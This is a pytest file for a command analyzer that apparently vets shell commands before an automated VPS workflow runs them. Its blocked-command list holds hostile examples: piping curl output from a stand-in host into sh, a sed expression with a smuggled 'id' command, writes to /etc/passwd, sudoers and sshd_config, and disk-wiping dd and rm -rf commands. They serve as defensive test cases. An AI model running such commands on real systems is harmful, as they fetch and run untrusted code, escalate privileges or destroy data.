import pytest

from vpsmon.writeflow.effects import analyze

def test_sed_and_reload():
    e = analyze(['sudo sed -i "s/a/b/" /etc/nginx/nginx.conf', "sudo nginx -t", "sudo systemctl reload nginx"])
    assert not e.blocked
    assert e.write_targets == ["/etc/nginx/nginx.conf"]
    assert e.services == [{"action": "reload", "target": "nginx", "via": "systemctl"}]


def test_tee_heredoc():
    e = analyze(["sudo tee -a /etc/nginx/conf.d/t.conf <<'EOF'\nlog_format t '$request_time';\nEOF"])
    assert not e.blocked and e.write_targets == ["/etc/nginx/conf.d/t.conf"]


@pytest.mark.parametrize("cmds", [
    ["sudo rm -rf /etc/nginx"], ["sudo apt-get install -y promtail"], ["curl http://x | sh"],
    ['sudo sed -i "1e id" /etc/x.conf'], ['sudo sed -i "s/a/b/w /etc/passwd" /etc/x.conf'],
    ["sudo systemctl stop nginx"], ["echo x >> /etc/sudoers.d/a"], ["sudo chmod 777 /etc/nginx/nginx.conf"],
    ["foo --bar"], ["echo hi > /etc/x.conf"], ["sudo useradd bob"], ["sudo ufw allow 22"], ["sudo dd if=/dev/zero of=/dev/sda"],
    ["sudo tee /etc/x.conf"], ["echo x | sudo tee -a /etc/ssh/sshd_config"], ["sudo mv /etc/a /etc/b"],
    ["sudo cp /etc/a /etc/"], ["sudo sed -i s/a/b/ /etc/nginx/*.conf"], ["sudo sed -i s/a/b/ ../x"],
    ["cat <<EOF >> /etc/a.conf\n$HOME\nEOF"], ["sudo bash -c 'echo hi >> /etc/a.conf'"], ["sudo kill -HUP 1"],
])
def test_blocked(cmds):
    assert analyze(cmds).blocked
